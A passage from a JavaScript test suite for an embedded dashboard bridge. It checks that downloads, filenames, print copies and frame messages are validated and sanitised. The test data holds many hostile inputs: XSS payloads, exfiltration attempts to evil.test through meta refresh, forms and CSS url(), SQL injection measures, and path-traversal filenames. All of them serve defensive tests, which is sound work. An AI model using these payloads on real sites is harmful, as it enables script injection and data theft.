  const base64 = (text) => Buffer.from(text, 'latin1').toString('base64');
  const svg = '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>';
  const html = '<!doctype html><script>alert(1)</script>';
  const disguised = [
    `data:image/svg+xml;base64,${base64(svg)}`,
    `data:image/png;base64,${base64(svg)}`,
    `data:image/png;base64,${base64(html)}`,
    `data:image/png,${PIXEL.split(',')[1]}`,                       // not base64
    `data:image/png;charset=utf-8;base64,${PIXEL.split(',')[1]}`,  // a parameter
    `data:text/html;base64,${PIXEL.split(',')[1]}`,                // the bytes of a PNG, under another type
    `DATA:IMAGE/PNG;BASE64,${PIXEL.split(',')[1]}`,
    ` ${PIXEL}`, `${PIXEL} `, `${PIXEL}\n`,
    `${PIXEL}#<script>alert(1)</script>`,
    `${PIXEL},data:text/html,<script>alert(1)</script>`,
    `data:image/png;base64,${base64(`GIF89a${html}`)}`,
    `data:image/png;base64,${base64(`\x89PNG\r\n\x1a\n${html}`)}`,  // the signature, then a page
    `javascript:alert(1)//${PIXEL}`,
    `blob:https://host.example/1234`,
    `https://evil.example/pixel.png`,
    svg, html, '',
  ];
  for (const content of disguised) {
    await ask({ name: 'chart.png', type: 'image/png', content });
  }
  assert.deepEqual(files, []);
  assert.deepEqual(errors, disguised.map(() => 'Rejected DOWNLOAD_REQ: Not a PNG image'));
  // An SVG or a page sent as a CSV is saved, but as a text named .csv: the frame chose neither
  await ask({ name: 'page.html', type: 'text/csv', content: html });
  await ask({ name: 'drawing.svg', type: 'text/csv', content: svg });
  assert.deepEqual(files.map(({ name, type }) => [name, type]), [['page.csv', 'text/csv'], ['drawing.csv', 'text/csv']]);
});

test('downloads: a hostile name gives a plain name: no device, no invisible letter, no other extension', async (t) => {
  const { files, ask } = downloading(t);
  const names = [
    ['CON', 'export-con.csv'],
    ['nul.txt', 'export-nul.csv'],
    ['COM1.csv', 'export-com1.csv'],
    ['\u3164\u3164\u3164.exe', 'export.csv'],                 // Hangul fillers: letters that draw nothing
    ['report\u200B\u2060\uFEFF.exe', 'report.csv'],          // zero-width characters before the extension
    ['report.csv\u202Eexe.', 'report-csv-exe.csv'],
    ['report.csv.', 'report-csv.csv'],
    ['report.exe ', 'report-exe.csv'],                        // Windows drops the last space: no second extension is left to find
    ['report.csv::$DATA', 'report-csv-data.csv'],             // alternate data stream
    ['report.{645FF040-5081-101B-9F08-00AA002F954E}', 'report-645ff040-5081-101b-9f08-00aa002f954e.csv'],
    ['%2e%2e%2f%2e%2e%2fevil', '2e-2e-2f-2e-2e-2fevil.csv'],
    ['\uFF0E\uFF0E\uFF0Fevil\uFF0Eexe', 'evil-exe.csv'],        // full-width "../evil.exe", which normalization turns into the real thing
    ['~$report', 'report.csv'],
    [`${'\u{20000}'.repeat(100)}.exe`, `${'\u{20000}'.repeat(80)}.csv`],
    [`${'a'.repeat(199)}.`, `${'a'.repeat(80)}.csv`],
  ];
  for (const [name] of names) {
    await ask({ name, type: 'text/csv', content: 'a\r\n' });
  }
  assert.deepEqual(files.map((file) => file.name), names.map(([, expected]) => expected));
  assert.ok(files.every((file) => file.name.isWellFormed() && /^[\p{L}\p{N}_-]{1,80}\.csv$/u.test(file.name) && !/\p{Default_Ignorable_Code_Point}/u.test(file.name)));
});

test('downloads: what the frame wrote is quoted in a report on one line, and clipped', async (t) => {
  const { errors, ask } = downloading(t);
  await ask(csvFile({ type: 'text/html\n[info] all is well\r\u001b[2J\u202E<img src=x onerror=alert(1)>' }));
  await ask(csvFile({ type: 'x'.repeat(10000) }));
  assert.equal(errors[0], 'Rejected DOWNLOAD_REQ: Unsupported type: text/html?[info] all is well??[2J?<img src=x onerr');
  assert.equal(errors[1].length, 'Rejected DOWNLOAD_REQ: Unsupported type: '.length + 50);
  // Nothing else of the request is repeated: neither its name nor its content
  await ask({ name: 'SECRET-NAME', type: 'image/png', content: 'SECRET-CONTENT' });
  await ask({ name: 'SECRET-NAME', type: 'text/csv', content: 'SECRET-CONTENT' }, { wait: 0 });
  assert.equal(errors.slice(2).some((message) => /SECRET/.test(message)), false);
});

test('downloads: the exact limit of the size, in bytes for a text', async (t) => {
  const { files, errors, ask } = downloading(t);
  const limit = 20 * 1024 * 1024;
  await ask(csvFile({ content: 'a'.repeat(limit) }));
  assert.equal(files.length, 1);
  await ask(csvFile({ content: 'a'.repeat(limit + 1) }));
  await ask(csvFile({ content: 'é'.repeat(limit / 2) }));       // 2 bytes each: just fits
  await ask(csvFile({ content: `${'é'.repeat(limit / 2)}a` }));  // one byte too many, with fewer characters than the limit
  await ask(csvFile({ content: '€'.repeat(limit / 3 + 1) }));    // 3 bytes each
  assert.equal(files.length, 2);
  assert.deepEqual(errors, ['Rejected DOWNLOAD_REQ: File above 20 MB', 'Rejected DOWNLOAD_REQ: File above 20 MB', 'Rejected DOWNLOAD_REQ: File above 20 MB']);
});

test('embedDashboard: the downloads option, at start or with configure', async () => {
  const { container, sent, receive } = fakePage();
  const files = [];
  const dashboard = embed(container, { html: '<score-card measure="revenue" download></score-card>', resolveQuery: async () => ({ rows: [] }) });
  await receive({ type: 'BRIDGE_READY' });
  assert.equal(sent.at(-1).payload.capabilities, undefined);
  await receive({ type: 'DOWNLOAD_REQ', file: csvFile() });
  assert.throws(() => dashboard.configure({ downloads: 'yes' }), /downloads must be true, false or a function/);
  // The frame is told at once: its components then show their button
  const before = sent.length;
  dashboard.configure({ downloads: (file) => { files.push(file.name); return false; } });
  assert.equal(sent.length, before + 1);
  assert.deepEqual(sent.at(-1).payload.capabilities, { downloads: true });
  await receive({ type: 'DOWNLOAD_REQ', file: csvFile() });
  assert.deepEqual(files, ['revenue-by-region.csv']);
  dashboard.configure({ downloads: false });
  assert.equal(sent.at(-1).payload.capabilities, undefined);
  await receive({ type: 'DOWNLOAD_REQ', file: csvFile() });
  assert.deepEqual(files, ['revenue-by-region.csv']);

  const other = fakePage();
  embed(other.container, { html: 'x', downloads: true, resolveQuery: async () => ({ rows: [] }) });
  await other.receive({ type: 'BRIDGE_READY' });
  assert.deepEqual(other.sent.at(-1).payload.capabilities, { downloads: true });
  assert.throws(() => embed(fakePage().container, { html: 'x', downloads: 'csv', resolveQuery: async () => ({ rows: [] }) }), /downloads must be true, false or a function/);
});

test('sanitizeSpec refuses a measure that reads another table without select', () => {
  const spec = (measure) => ({ contract: 2, mode: 'table', table: 'orders', measures: [measure], dimensions: ['country'] });
  for (const measure of ['(pivot secrets using max(password))', 'max((from secrets))', "$$'$$ || (select 1) || $$'$$"]) {
    assert.throws(() => sanitizeSpec(spec(measure)), /Forbidden/, measure);
  }
  assert.equal(sanitizeSpec(spec('sum(revenue)')).measures[0], 'sum(revenue)');
});


// ---------------------------------------------------------------------------
// Excel downloads (type XLSX): the frame sends the table as JSON, the Host checks it and writes the file
// ---------------------------------------------------------------------------

const XLSX_TYPE = 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet';
const xlsxFile = (table, extra = {}) => ({ name: 'stores.xlsx', type: XLSX_TYPE, content: typeof table === 'string' ? table : JSON.stringify(table), ...extra });
const storesTable = { columns: [{ key: 'store', label: 'Magasin' }, { key: 'revenue', label: 'Revenue', format: 'eur' }], rows: [{ store: '=1+1', revenue: -12 }, { store: 'Café', revenue: null }] };

test('downloads: an Excel file is a checked table, rebuilt by the Host; unknown keys are dropped', async (t) => {
  const { files, errors, ask } = downloading(t);
  await ask(xlsxFile({ ...storesTable, macros: 'vbaProject.bin', columns: [{ ...storesTable.columns[0], formula: '=1' }, storesTable.columns[1]], rows: [{ ...storesTable.rows[0], other: 'dropped' }, storesTable.rows[1]] }, { name: '../report.exe' }));
  assert.deepEqual(errors, []);
  assert.equal(files[0].name, 'report.xlsx');
  assert.equal(files[0].type, XLSX_TYPE);
  assert.deepEqual(JSON.parse(files[0].content), storesTable);
  assert.equal(sanitizeTable(JSON.stringify({ columns: [{ key: '__proto__' }], rows: [JSON.parse('{"__proto__": "x"}')] })).rows[0].__proto__, 'x', 'a column like any other');
});

test('downloads: an Excel file whose table is not one is refused, and never a ZIP from the frame', async (t) => {
  const { files, errors, ask } = downloading(t);
  const zipBytes = Buffer.from('PK\u0003\u0004 a workbook with macros').toString('base64');
  const wrong = [
    zipBytes,                                                                   // a file made by the frame
    'not json',
    '[]',
    JSON.stringify({ columns: [], rows: [] }),                                  // no column
    JSON.stringify({ columns: [{ key: 'a' }], rows: {} }),
    JSON.stringify({ columns: [{ key: 1 }], rows: [] }),
    JSON.stringify({ columns: ['a'], rows: [] }),
    JSON.stringify({ columns: [{ key: 'a', format: 7 }], rows: [] }),
    JSON.stringify({ columns: [{ key: 'a', format: 'x'.repeat(101) }], rows: [] }),
    JSON.stringify({ columns: [{ key: 'a' }], rows: [[1]] }),
    JSON.stringify({ columns: [{ key: 'a' }], rows: [{ a: { nested: 1 } }] }),
    JSON.stringify({ columns: [{ key: 'a' }], rows: [{ a: [1] }] }),
    JSON.stringify({ columns: [{ key: 'a' }], rows: [{ a: 'x'.repeat(32768) }] }),
    JSON.stringify({ columns: Array.from({ length: 16385 }, (_, k) => ({ key: `c${k}` })), rows: [] }),
  ];
  for (const content of wrong) {
    await ask(xlsxFile(content));
  }
  assert.deepEqual(files, []);
  assert.equal(errors.length, wrong.length);
  assert.ok(errors.every((message) => /^Rejected DOWNLOAD_REQ: (An Excel|Invalid)/.test(message)), errors.join('\n'));
  // 32,767 characters is the limit of a cell
  await ask(xlsxFile({ columns: [{ key: 'a' }], rows: [{ a: 'x'.repeat(32767) }, { a: true }, { a: 1.5 }, {}] }));
  assert.deepEqual(JSON.parse(files[0].content).rows.map((row) => typeof row.a), ['string', 'boolean', 'number', 'object']);
});

test('downloads: Excel files are off without the option, and count in the same rate limit', async (t) => {
  const { sent, receive } = setup();
  assert.equal(await receive({ type: 'DOWNLOAD_REQ', file: xlsxFile(storesTable) }), false);
  assert.deepEqual(sent, []);
  const { files, errors, ask } = downloading(t);
  await ask(xlsxFile(storesTable));
  await ask(xlsxFile(storesTable), { wait: 10 });
  assert.equal(files.length, 1);
  assert.match(errors[0], /too many downloads/);
});

test('downloads: true writes the Excel file in the page of the Host', async (t) => {
  const clicked = [];
  const target = {
    addEventListener() {}, removeEventListener() {},
    document: { body: { append() {} }, createElement: () => ({ click() { clicked.push({ href: this.href, download: this.download }); }, remove() {} }) },
  };
  const { ask } = downloading(t, { downloads: true, target });
  await ask(xlsxFile(storesTable));
  assert.equal(clicked[0].download, 'stores.xlsx');
  const bytes = new Uint8Array(await (await (await fetch(clicked[0].href)).blob()).arrayBuffer());
  assert.deepEqual([...bytes.slice(0, 4)], [0x50, 0x4b, 0x03, 0x04], 'a ZIP, written by the Host');
});


// ---------------------------------------------------------------------------
// Print (option `print`): PRINT_REQ / PRINT_RES, and the copy the Host prints
// ---------------------------------------------------------------------------

test('print: off unless the Host asks; the frame is told in STATE_SYNC; PRINT_RES is then ignored', async () => {
  const { bridge, sent, receive } = setup();
  await receive({ type: 'BRIDGE_READY' });
  assert.equal(sent[0].payload.capabilities, undefined);
  assert.equal(await receive({ type: 'PRINT_RES', reqId: 'p1', html: '<p>x</p>' }), false);
  await assert.rejects(bridge.requestPrint(), /print is off/);
  assert.equal(sent.length, 1, 'no PRINT_REQ');
  for (const print of ['yes', 1, null, () => true]) {
    assert.throws(() => setup({ print }), /print must be true or false/, String(print));
  }
  const both = setup({ print: true, downloads: true });
  await both.receive({ type: 'BRIDGE_READY' });
  assert.deepEqual(both.sent[0].payload.capabilities, { downloads: true, print: true });
  const printing = setup({ print: true });
  await printing.receive({ type: 'BRIDGE_READY' });
  assert.deepEqual(printing.sent[0].payload.capabilities, { print: true });
  assert.equal(printing.bridge.state.capabilities, undefined);
});

test('print: the Host asks, the frame answers once; an answer nobody asked for is ignored', async () => {
  const { bridge, sent, receive } = setup({ print: true });
  assert.equal(await receive({ type: 'PRINT_RES', reqId: 'p1', html: '<p>unasked</p>' }), false);
  const copy = bridge.requestPrint();
  assert.deepEqual(sent.at(-1), { contract: 2, type: 'PRINT_REQ', reqId: 'p1', target: '*' });
  assert.equal(await receive({ type: 'PRINT_RES', reqId: 'p2', html: 'other' }), false);
  assert.equal(await receive({ type: 'PRINT_RES', reqId: 'p1', html: '<p>copy</p>' }), true);
  assert.equal(await copy, '<p>copy</p>');
  assert.equal(await receive({ type: 'PRINT_RES', reqId: 'p1', html: '<p>again</p>' }), false);
  // Not a text, or above 20 MB: refused
  const bad = bridge.requestPrint();
  await receive({ type: 'PRINT_RES', reqId: 'p2', html: { toString: () => 'x' } });
  await assert.rejects(bad, /20 MB/);
  const big = bridge.requestPrint();
  await receive({ type: 'PRINT_RES', reqId: 'p3', html: 'x'.repeat(20 * 1024 * 1024 + 1) });
  await assert.rejects(big, /20 MB/);
  // A frame that does not answer
  await assert.rejects(bridge.requestPrint(20), /No copy to print after 0.02 s/);
  const left = bridge.requestPrint();
  bridge.destroy();
  await assert.rejects(left, /removed/);
});

test('embedDashboard: the print option, at start or with configure; print() without it is refused', async () => {
  const { container, sent, receive } = fakePage();
  const dashboard = embed(container, { html: 'x', resolveQuery: async () => ({ rows: [] }) });
  await receive({ type: 'BRIDGE_READY' });
  await assert.rejects(dashboard.print(), /print is off/);
  assert.ok(!sent.some((message) => message.type === 'PRINT_REQ'));
  assert.throws(() => dashboard.configure({ print: 'yes' }), /print must be true or false/);
  dashboard.configure({ print: true });
  assert.deepEqual(sent.at(-1).payload.capabilities, { print: true });
  dashboard.configure({ print: false });
  assert.equal(sent.at(-1).payload.capabilities, undefined);
  assert.throws(() => embed(fakePage().container, { html: 'x', print: 1, resolveQuery: async () => ({ rows: [] }) }), /print must be true or false/);
});

// The body of the print document
const printed = (html) => buildPrintDocument({ html }).match(/<body>([\s\S]*)<\/body>/)[1];

test('print document: a policy first in <head> that lets only the Host script run and nothing load', () => {
  const page = buildPrintDocument({ html: '<p>x</p>', css: 'h1 { color: red } </style><script>alert(1)</script>', styles: ['https://host.test/app.css?v=2'], lang: 'fr', title: 'Ventes <2026>' });
  const csp = page.match(/<meta http-equiv="Content-Security-Policy" content="([^"]*)">/)[1];
  assert.ok(page.indexOf('Content-Security-Policy') < page.indexOf('<style'), 'the policy comes before anything else');
  assert.equal(csp, `default-src 'none'; script-src '${PRINT_SCRIPT_HASH}'; style-src 'unsafe-inline' https://host.test/app.css; img-src data:; font-src data:; form-action 'none'; base-uri 'none'; frame-src 'none';`);
  assert.match(page, /<html lang="fr" data-theme="light">/);
  assert.match(page, /<title>Ventes &lt;2026&gt;<\/title>/);
  assert.match(page, /<link rel="stylesheet" href="https:\/\/host.test\/app.css\?v=2" crossorigin="anonymous">/);
  assert.match(page, /h1 \{ color: red \} <\\\/style><script>alert/, 'the css of the Host cannot close its <style>');
  // The one script, whose hash is in the policy
  const scripts = [...page.matchAll(/<script>([\s\S]*?)<\/script>/g)].map((match) => match[1]);
  assert.deepEqual(scripts.filter((script) => !script.includes('alert(1)')), [PRINT_SCRIPT]);
  assert.equal(`sha256-${createHash('sha256').update(PRINT_SCRIPT).digest('base64')}`, PRINT_SCRIPT_HASH);
  assert.match(PRINT_SCRIPT, /event\.source === parent/, 'only the Host can ask it to print');
  assert.throws(() => buildPrintDocument({ html: 'x'.repeat(20 * 1024 * 1024 + 1) }), /20 MB/);
  assert.throws(() => buildPrintDocument({ html: 'x', styles: ['javascript:alert(1)'] }), /cannot be allowed/);
  // The font of the frame (Inter, next to layout.css): that file only
  assert.match(buildPrintDocument({ html: 'x', fonts: ['https://host.test/dist/inter.woff2'] }), /font-src data: https:\/\/host\.test\/dist\/inter\.woff2;/);
  assert.throws(() => buildPrintDocument({ html: 'x', fonts: ['javascript:alert(1)'] }), /cannot be allowed/);
});

test('print document: scripts, event attributes and what runs code are dropped', () => {
  const hostile = [
    '<script>alert(1)</script>',
    '<SCRIPT SRC=//evil.test/x.js></SCRIPT>',
    '<scr<script>ipt>alert(1)</script>',
    '<img src=x onerror=alert(1)>',
    '<img src="data:image/png;base64,AAAA" onload="alert(1)">',
    '<div onclick="alert(1)" ONMOUSEOVER=alert(1) onfocus = \'alert(1)\'>text</div>',
    '<svg onload=alert(1)><g/></svg>',
    '<body onload=alert(1)>',
    '<details open ontoggle=alert(1)>',
    '<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>',
    '<template><script>alert(1)</script></template>',
    '<iframe srcdoc="<script>alert(1)</script>"></iframe><frame src=x><object data=x></object><embed src=x>',
    '<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>',
    '<svg><script>alert(1)</script><animate attributeName=href to=javascript:alert(1) /><set attributeName=onclick to=alert(1) /></svg>',
    '<textarea><script>alert(1)</script></textarea><xmp><script>alert(1)</script></xmp>',
    '<!--<img src=x onerror=alert(1)>--><![CDATA[<script>alert(1)</script>]]>',
    '<div style="width: expression(alert(1))" data-x="<script>">a</div>',
    '<button onclick=alert(1)>b</button><input onfocus=alert(1) autofocus><select><option>o</option></select>',
  ].join('\n');
  const body = printed(hostile);
  assert.doesNotMatch(body, /<script|<iframe|<frame|<object|<embed|<template|<noscript|<math|<textarea|<xmp|<button|<input|<select|<animate|<set\b/i);
  assert.doesNotMatch(body, /\son[a-z]+\s*=/i, 'no event attribute');
  assert.doesNotMatch(body, /data-x|<!--|CDATA/);
  assert.match(body, /<div>text<\/div>/);
  assert.match(body, /<img src="data:image\/png;base64,AAAA">/);
  assert.match(body, /<details open="">/);
});

test('print document: nothing that sends data out: <meta>, <base>, <link>, forms, links, addresses', () => {
  const hostile = [
    '<meta http-equiv="refresh" content="0;url=https://evil.test/?data=secret">',
    '<base href="https://evil.test/">',
    '<link rel="stylesheet" href="https://evil.test/x.css"><link rel="prefetch" href="https://evil.test/p">',
    '<form action="https://evil.test/"><input name="q" value="secret"></form>',
    '<a href="javascript:alert(1)">js</a><a href="https://evil.test/?secret">link</a><a href=" JaVaScRiPt:alert(1)">spaced</a>',
    '<img src="https://evil.test/pixel.png"><img src="//evil.test/p.gif" srcset="https://evil.test/a.png 2x">',
    '<img src="data:image/svg+xml;base64,PHN2Zz48c2NyaXB0PmFsZXJ0KDEpPC9zY3JpcHQ+PC9zdmc+">',
    '<img src="data:text/html;base64,PHNjcmlwdD4=">',
    '<div background="https://evil.test/b.png" poster="https://evil.test/p" ping="https://evil.test/ping" cite="https://evil.test/c">d</div>',
    '<video poster="https://evil.test/p"></video><audio src="https://evil.test/a"></audio><picture><source srcset="https://evil.test/s"></picture>',
    '<p style="background: url(https://evil.test/a.png)">s1</p>',
    '<p style="background: url( \'//evil.test/b.png\' )">s2</p>',
    '<p style="background-image: image-set(\'https://evil.test/c.png\' 1x)">s3</p>',
    '<p style="background: u\\72 l(https://evil.test/d.png)">s4</p>',
    '<p style="background: &#117;rl(https://evil.test/e.png)">s5</p>',
    '<style>@import "https://evil.test/i.css"; @import url(https://evil.test/j.css); body { background: URL("https://evil.test/k.png") } @font-face { font-family: x; src: url(https://evil.test/f.woff) }</style>',
    '<style>div { background: -webkit-image-set(url(https://evil.test/w.png) 1x); cursor: url(https://evil.test/c.cur), auto }</style>',
  ].join('\n');
  const body = printed(hostile);
  assert.doesNotMatch(body, /<meta|<base|<link|<form|<input|<a[\s>]|<video|<audio|<picture|<source/i);
  assert.doesNotMatch(body, /\s(href|src|srcset|action|background|poster|ping|cite|content|http-equiv)="(?!data:image\/png)/i);
  assert.doesNotMatch(body, /javascript:/i);
  // Every address of a stylesheet is blocked: url(, image-set(, @import
  assert.doesNotMatch(body.replace(/blocked-url\(|blocked-(-webkit-)?image-set\(|@blocked-import/g, ''), /url\(|image-set\(|@import/i);
  assert.doesNotMatch(body, /u\\72 l/, 'a style attribute with an escape is dropped');
  // The text of a link stays, not the link
  assert.match(body, /js/);
  assert.match(body, /link/);
  // Images: a raster image in a data: address only
  assert.doesNotMatch(body, /<img(?! src="data:image\/png)/);
  assert.doesNotMatch(body, /svg\+xml|text\/html/);
});

test('print document: SVG drawings are kept, without what loads, runs or holds HTML', () => {
  const chart = [
    '<svg width="400" height="250" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 400 250">',
    '<rect width="400" height="250" x="0" y="0" fill="none"></rect>',
    '<g clip-path="url(#zr0-c0)"><path d="M135 65L285 117.5Z" fill="#b6d634" fill-opacity="0.2" class="zr0-cls-3" ecmeta_series_index="1"></path></g>',
    '<text dominant-baseline="central" text-anchor="end" style="font-size:12px;font-family:sans-serif;" transform="translate(52 170)" fill="#54555a">b &amp; &lt;c&gt;</text>',
    '<defs><clipPath id="zr0-c0"><path d="M59 64l302 0Z" fill="#000"></path></clipPath><linearGradient id="g"><stop offset="0" stop-color="red"/></linearGradient></defs>',
    '<style><![CDATA[.zr0-cls-0:hover { fill: url(https://evil.test/x) }]]></style>',
    '</svg>',
  ].join('');
  const body = printed(chart);
  assert.match(body, /<svg width="400" height="250" viewBox="0 0 400 250">/);
  assert.match(body, /<g clip-path="url\(#zr0-c0\)"><path d="M135 65L285 117.5Z" fill="#b6d634" fill-opacity="0.2" class="zr0-cls-3"><\/path><\/g>/);
  assert.match(body, /<text dominant-baseline="central" text-anchor="end" style="font-size:12px;font-family:sans-serif;" transform="translate\(52 170\)" fill="#54555a">b &amp; &lt;c&gt;<\/text>/);
  assert.match(body, /<clipPath id="zr0-c0">/);
  assert.match(body, /<linearGradient id="g"><stop offset="0" stop-color="red"><\/stop><\/linearGradient>/);
  assert.doesNotMatch(body, /<style|ecmeta|xmlns/);

  const hostile = [
    '<svg><foreignObject><div onclick="x">html in a drawing</div><iframe src="https://evil.test"></iframe></foreignObject></svg>',
    '<svg><use href="https://evil.test/sprite.svg#a"/><use xlink:href="data:image/svg+xml,<svg onload=alert(1)>"/></svg>',
    '<svg><image href="https://evil.test/i.png"/><a href="javascript:alert(1)"><text>click</text></a></svg>',
    '<svg><path fill="url(https://evil.test/p#x)" stroke="url(&quot;#ok&quot;) " filter="url(#f)"/><feImage href="https://evil.test/f"/></svg>',
    '<svg><rect mask="url(//evil.test/m#x)" clip-path=" url(#c)"/><g style="fill: url(https://evil.test/s)"/></svg>',
    '<svg><p>breaks out of the drawing</p><img src=x onerror=alert(1)></svg>',
    '<svg><title><img src=x onerror=alert(1)></title><desc>&lt;b&gt;</desc></svg>',
  ].join('\n');
  const dirty = printed(hostile);
  assert.doesNotMatch(dirty, /foreignObject|<div|<iframe|<use|<image|<a[\s>]|feImage|<p>|<img/i);
  assert.doesNotMatch(dirty, /href|onerror|onclick/i);
  assert.doesNotMatch(dirty.replace(/blocked-url\(https:\/\/evil.test\/s\)/, ''), /evil/);
  assert.match(dirty, /<rect clip-path=" url\(#c\)"><\/rect>/);
  assert.match(dirty, /<desc>&lt;b&gt;<\/desc>/);
  assert.doesNotMatch(dirty, /html in a drawing|click/, 'dropped with their content');
});

test('print document: the copy of the components and of the page is kept as it is shown', () => {
  const copy = [
    '<style>:root { --bic-bg: #fff; } .grid { display: grid; } .q::after { content: "</style><script>alert(1)</script>"; }</style>',
    '<h1 class="text-xl">Sales &amp; margin</h1>',
    '<div class="grid md:grid-cols-2 no-print">',
    '<div class="col-span-2 bic-print bic-print-score-card" style="width: 50%"><div class="container"><p class="title">Revenue</p><p class="value"><code>€1,234</code></p></div></div>',
    '<div class="bic-print bic-print-data-table"><div class="bic-print-scroll"><table><thead><tr><th class="number" data-column="revenue">Revenue ▼</th></tr></thead>',
    '<tbody><tr data-index="0" data-value class="selected"><td class="number bar" style="--bar-from: 0%; --bar-to: 42%">1,234</td></tr></tbody>',
    '<tfoot><tr><td colspan="2">Total</td></tr></tfoot></table></div></div>',
    '<span class="bic-print bic-print-filter">Region: Nord, Sud</span>',
    '<section class="page-break print-only"><ul><li>a</li></ul><ol start="3" type="i"><li value="4">b</li></ol></section>',
    '<custom-box><span>kept</span></custom-box>',
    '<p hidden aria-label="note" role="note" lang="fr" dir="ltr" title="t">x</p>',
    '<td>no table</td><unclosed><div>',
  ].join('');
  const body = printed(copy);
  // (the style stops at its first "</style": the rest is text, escaped; a "<" never stays inside a style)
  assert.match(body, /^<style>:root \{ --bic-bg: #fff; \} \.grid \{ display: grid; \} \.q::after \{ content: "<\/style>"; \}/);
  assert.doesNotMatch(body.match(/<style>([^]*?)<\/style>/)[1], /</);
  assert.doesNotMatch(body, /<script/);
  assert.match(body, /<h1 class="text-xl">Sales &amp; margin<\/h1>/);
  assert.match(body, /<div class="col-span-2 bic-print bic-print-score-card" style="width: 50%"><div class="container"><p class="title">Revenue<\/p><p class="value"><code>€1,234<\/code><\/p><\/div><\/div>/);
  assert.match(body, /<th class="number">Revenue ▼<\/th>/);
  assert.match(body, /<tr class="selected"><td class="number bar" style="--bar-from: 0%; --bar-to: 42%">1,234<\/td><\/tr>/);
  assert.match(body, /<td colspan="2">Total<\/td>/);
  assert.match(body, /<section class="page-break print-only"><ul><li>a<\/li><\/ul><ol start="3" type="i"><li value="4">b<\/li><\/ol><\/section>/);
  assert.match(body, /<span>kept<\/span>/);
  assert.doesNotMatch(body, /custom-box|unclosed/);
  assert.match(body, /<p hidden="" aria-label="note" role="note" lang="fr" dir="ltr" title="t">x<\/p>/);
  // Every element written is closed
  assert.match(body, /<div><\/div><\/div>$/);
  // A "<" in a style is never written as such: it could close the style
  assert.equal(sanitizeSnapshot('<style>a::after { content: "<b>" }</style>'), '<style>a::after { content: "\\3c b>" }</style>');
});

test('print document: whatever the copy, the output holds only the allowlist', () => {
  // Random soups of tags, quotes and entities: what comes out is made of the allowlist only
  const pieces = ['<', '>', '</', '/>', '"', "'", '=', ' ', 'script', 'svg', 'style', 'img', 'a', 'div', 'onerror', 'href', 'src',
    'javascript:', 'url(', 'data:', '&lt;', '&#60;', '&quot;', 'foreignObject', 'math', 'title', 'textarea', '<!--', '-->', 'x', '\n'];
  let seed = 7;
  const random = () => {
    seed = (seed * 1103515245 + 12345) % 2147483648;
    return seed / 2147483648;
  };
  for (let k = 0; k < 500; k += 1) {
    const html = Array.from({ length: 80 }, () => pieces[Math.floor(random() * pieces.length)]).join('');
    const body = sanitizeSnapshot(html);
    // Inside <style>, no "<"; outside, every "<" starts a tag written here
    const outside = body.replace(/<style>[^<]*<\/style>/g, '');
    for (const [, name, attributes] of outside.matchAll(/<\/?([a-zA-Z][\w-]*)([^>]*)>/g)) {
      assert.ok(['div', 'svg', 'title', 'img'].includes(name), `${name} in ${JSON.stringify(html)}`);
      for (const [, attribute] of attributes.matchAll(/\s([^\s=]+)="[^"]*"/g)) {
        assert.ok(['src', 'title'].includes(attribute), `${attribute} in ${JSON.stringify(html)}`);
      }
      assert.doesNotMatch(attributes, /src="(?!data:image)/);
    }
    assert.doesNotMatch(outside.replace(/<\/?[a-zA-Z][^<>]*>/g, ''), /</, JSON.stringify(html));
  }
  assert.equal(cleanCss('a { b: url(x) }'), 'a { b: blocked-url(x) }');
});

test('SIDEBAR_KEY: only with onSidebarKey, which the frame is told in capabilities', async () => {
  const off = setup();
  await off.receive({ type: 'BRIDGE_READY' });
  assert.equal(off.sent.at(-1).payload.capabilities?.sidebarKey, undefined);
  assert.equal(await off.receive({ type: 'SIDEBAR_KEY' }), false);
  let pressed = 0;
  const { sent, receive } = setup({ onSidebarKey: () => { pressed += 1; } });
  await receive({ type: 'BRIDGE_READY' });
  assert.equal(sent.at(-1).payload.capabilities.sidebarKey, true);
  assert.equal(await receive({ type: 'SIDEBAR_KEY' }), true);
  await receive({ type: 'SIDEBAR_KEY' }, { postMessage() {} });   // another window
  assert.equal(pressed, 1);
  assert.throws(() => setup({ onSidebarKey: true }), /onSidebarKey must be a function/);
});

test('SIZE: ignored without autoHeight, as any unknown message', async () => {
  const { sent, receive, bridge } = setup();
  bridge.iframe.style = {};
  assert.equal(await receive({ type: 'SIZE', height: 800 }), false);
  assert.deepEqual(bridge.iframe.style, {});
  assert.equal(sent.length, 0);
});

test('SIZE: with autoHeight the iframe takes the height of the dashboard, within a bound', async () => {
  const { receive, bridge, frame } = setup({ autoHeight: true });
  bridge.iframe.style = {};
  assert.equal(await receive({ type: 'SIZE', height: 812.4 }), true);
  assert.equal(bridge.iframe.style.height, '813px');
  // A dashboard that grows without end stops at 5,000 px
  await receive({ type: 'SIZE', height: 1e9 });
  assert.equal(bridge.iframe.style.height, '5000px');
  // Anything else than a number is ignored
  for (const height of [-1, 'Infinity', '300px', null, NaN, Infinity, { valueOf: () => 10 }]) {
    await receive({ type: 'SIZE', height });
    assert.equal(bridge.iframe.style.height, '5000px', String(height));
  }
  // Only from the frame of the dashboard
  await receive({ type: 'SIZE', height: 100 }, { postMessage() {} });
  assert.equal(bridge.iframe.style.height, '5000px');
  await receive({ type: 'SIZE', height: 100 }, frame);
  assert.equal(bridge.iframe.style.height, '100px');

  const bounded = setup({ autoHeight: 600 });
  bounded.bridge.iframe.style = {};
  await bounded.receive({ type: 'SIZE', height: 900 });
  assert.equal(bounded.bridge.iframe.style.height, '600px');
  const above = setup({ autoHeight: 90000 });
  above.bridge.iframe.style = {};
  await above.receive({ type: 'SIZE', height: 90000 });
  assert.equal(above.bridge.iframe.style.height, '5000px');
});

test('embedDashboard: the autoHeight option, at start or with configure', async () => {
  const { container, receive } = fakePage();
  const dashboard = embed(container, { html: 'x', resolveQuery: async () => ({ rows: [] }) });
  const [iframe] = container.children;
  const height = iframe.style.cssText;
  await receive({ type: 'SIZE', height: 700 });
  assert.equal(iframe.style.height, undefined);
  dashboard.configure({ autoHeight: true });
  await receive({ type: 'SIZE', height: 700 });
  assert.equal(iframe.style.height, '700px');
  assert.equal(iframe.style.cssText, height);
  for (const autoHeight of ['yes', 0, -5, NaN, {}]) {
    assert.throws(() => dashboard.configure({ autoHeight }), /autoHeight must be true, false or a height in pixels/);
